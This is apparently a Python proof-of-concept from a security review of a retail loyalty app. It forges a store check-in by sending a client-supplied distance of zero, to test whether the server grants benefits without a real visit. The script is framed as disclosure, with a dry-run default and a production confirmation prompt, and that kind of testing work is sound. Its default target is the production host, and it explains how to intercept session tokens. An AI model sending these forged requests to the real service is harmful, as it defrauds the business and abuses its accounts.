#!/usr/bin/env python3
"""
PoC — Hallazgo #5 (Bellisima): el "check-in" en tienda (StepIn) se valida
con una distancia que calcula y manda el propio cliente
===========================================================================

Qué demuestra
-------------
`MovimientosCliente/StepIn` recibe `distanciastepin` ya calculada por la
app (y también `latitud`/`longitud`), en vez de que el backend recalcule la
distancia real a partir de las coordenadas. Este script manda esa petición
con `distanciastepin = 0` (como si estuvieras parado justo en la tienda),
sin que el dispositivo necesite estar ahí realmente, para que el equipo de
backend confirme si el servidor:
  (a) confía en el campo `distanciastepin` tal cual -> otorga el beneficio
      aunque la distancia real (calculada con lat/lon) sea enorme, o
  (b) ignora `distanciastepin` y recalcula él mismo con `latitud`/`longitud`
      -> en ese caso este PoC no debería dar el beneficio salvo que también
      se manden coordenadas falsas de esa sucursal.

No requiere la clave de ningún otro hallazgo: usa una sesión YA
AUTENTICADA de verdad (necesitas el `Token` de una cuenta de prueba, el que
la app recibe al hacer login normal — este script no lo genera ni lo
forja).

IMPORTANTE — cómo usarlo de forma segura
-----------------------------------------
1. SOLO en un entorno de pruebas / staging, con una cuenta de prueba
   tuya y una sucursal de prueba. Nunca con la cuenta de un cliente real
   ni contra producción salvo que tengas autorización explícita.
2. Por defecto este script solo CONSTRUYE e imprime la petición
   (dry-run). Mandarla de verdad requiere `--send`, y si el host es el de
   producción (`187.157.175.146:7080`), pide una confirmación explícita
   adicional.
3. Para conseguir el `--token` y el `--clienteid` de una cuenta de prueba:
   inicia sesión normal en la app con esa cuenta e intercepta la petición
   a `Clientes/Login` con un proxy (mitmproxy/Burp) para ver el `Token` y
   el `clienteid` que te devuelve el servidor.

Uso
---
    # solo construir e imprimir la petición (no manda nada):
    python3 poc_stepin_fake_distance.py --token "<token de prueba>" \\
        --clienteid 12345 --sucursalid 1 --empresaid 1

    # mandarla de verdad, contra staging:
    python3 poc_stepin_fake_distance.py --token "<token>" --clienteid 12345 \\
        --sucursalid 1 --empresaid 1 \\
        --send --base-url http://staging.ejemplo.com:7080/Connection/api/
"""

import argparse
import json

PATH = "MovimientosCliente/StepIn"
PROD_BASE_URL = "http://187.157.175.146:7080/Connection/api/"


def build_request(clienteid: int, sucursalid: int, empresaid: int,
                   distancia: float, lat: float, lon: float, token: str):
    body = {
        "distanciastepin": distancia,   # <- el valor que se intenta falsificar
        "sucursalid": sucursalid,
        "clienteid": clienteid,
        "tipo_movimientoid": 1,
        "empresaid": empresaid,
        "latitud": lat,
        "longitud": lon,
    }
    headers = {
        "Content-Type": "application/json; charset=utf-8",
        "Token": token,
    }
    return body, headers


def main():
    ap = argparse.ArgumentParser(description=__doc__, formatter_class=argparse.RawDescriptionHelpFormatter)
    ap.add_argument("--token", required=True, help="Token de sesión de una cuenta de PRUEBA ya logueada")
    ap.add_argument("--clienteid", type=int, required=True, help="clienteid de esa cuenta de prueba")
    ap.add_argument("--sucursalid", type=int, required=True, help="id de la sucursal de prueba a 'visitar'")
    ap.add_argument("--empresaid", type=int, required=True, help="id de la empresa/marca de esa sucursal")
    ap.add_argument("--distancia", type=float, default=0.0, help="distanciastepin falsa a mandar, en metros (default 0 = 'justo en la puerta')")
    ap.add_argument("--lat", type=float, default=0.0, help="latitud a mandar (default 0.0, lejos de cualquier sucursal real)")
    ap.add_argument("--lon", type=float, default=0.0, help="longitud a mandar (default 0.0)")
    ap.add_argument(
        "--base-url",
        default=PROD_BASE_URL,
        help="Host contra el que se manda si se usa --send. Por defecto es el host de "
             "producción (Constante.BASE_URL) — cámbialo a tu staging antes de usar --send.",
    )
    ap.add_argument("--send", action="store_true", help="Mandar la petición de verdad (requiere confirmación si el host es producción).")
    args = ap.parse_args()

    body, headers = build_request(
        args.clienteid, args.sucursalid, args.empresaid,
        args.distancia, args.lat, args.lon, args.token,
    )

    print("=" * 70)
    print(f"PoC hallazgo #5 — StepIn con distancia falsa ({args.distancia} m)")
    print("=" * 70)
    print(f"POST {PATH}")
    for k, v in headers.items():
        print(f"{k}: {v}")
    print()
    print(json.dumps(body, indent=2, ensure_ascii=False))
    print()
    print(f"curl equivalente (contra {args.base_url}):")
    print(
        f"curl -X POST '{args.base_url.rstrip('/')}/{PATH}' "
        + " ".join(f"-H '{k}: {v}'" for k, v in headers.items())
        + f" -d '{json.dumps(body)}'"
    )

    if not args.send:
        print()
        print("[dry-run] No se mandó nada. Pasa --send (y --base-url si no es el tuyo) para enviarla de verdad.")
        return

    if args.base_url == PROD_BASE_URL:
        print(
            "\nADVERTENCIA: --base-url apunta al host de PRODUCCIÓN de la propia app. "
            "Esto mandaría la petición real contra ese servidor con una cuenta real. "
            "Usa --base-url con tu entorno de staging y una cuenta de prueba."
        )
        confirm = input("Escribe EXACTAMENTE 'ENTIENDO EL RIESGO' para continuar contra producción: ")
        if confirm.strip() != "ENTIENDO EL RIESGO":
            print("Cancelado.")
            return

    import urllib.request
    import urllib.error

    full_url = args.base_url.rstrip("/") + "/" + PATH
    data = json.dumps(body).encode()
    req = urllib.request.Request(full_url, data=data, headers=headers, method="POST")
    print(f"\n[send] Mandando POST a {full_url} ...")
    try:
        with urllib.request.urlopen(req, timeout=15) as resp:
            print(f"Status: {resp.status}")
            print(resp.read().decode(errors="replace"))
    except urllib.error.HTTPError as e:
        print(f"HTTP {e.code}")
        print(e.read().decode(errors="replace"))
    except Exception as e:
        print(f"Error de conexión: {e}")

    print(
        "\nSiguiente paso: revisa en staging si el movimiento/puntos se registró para "
        f"clienteid={args.clienteid} a pesar de la distancia/coordenadas falsas."
    )


if __name__ == "__main__":
    main()
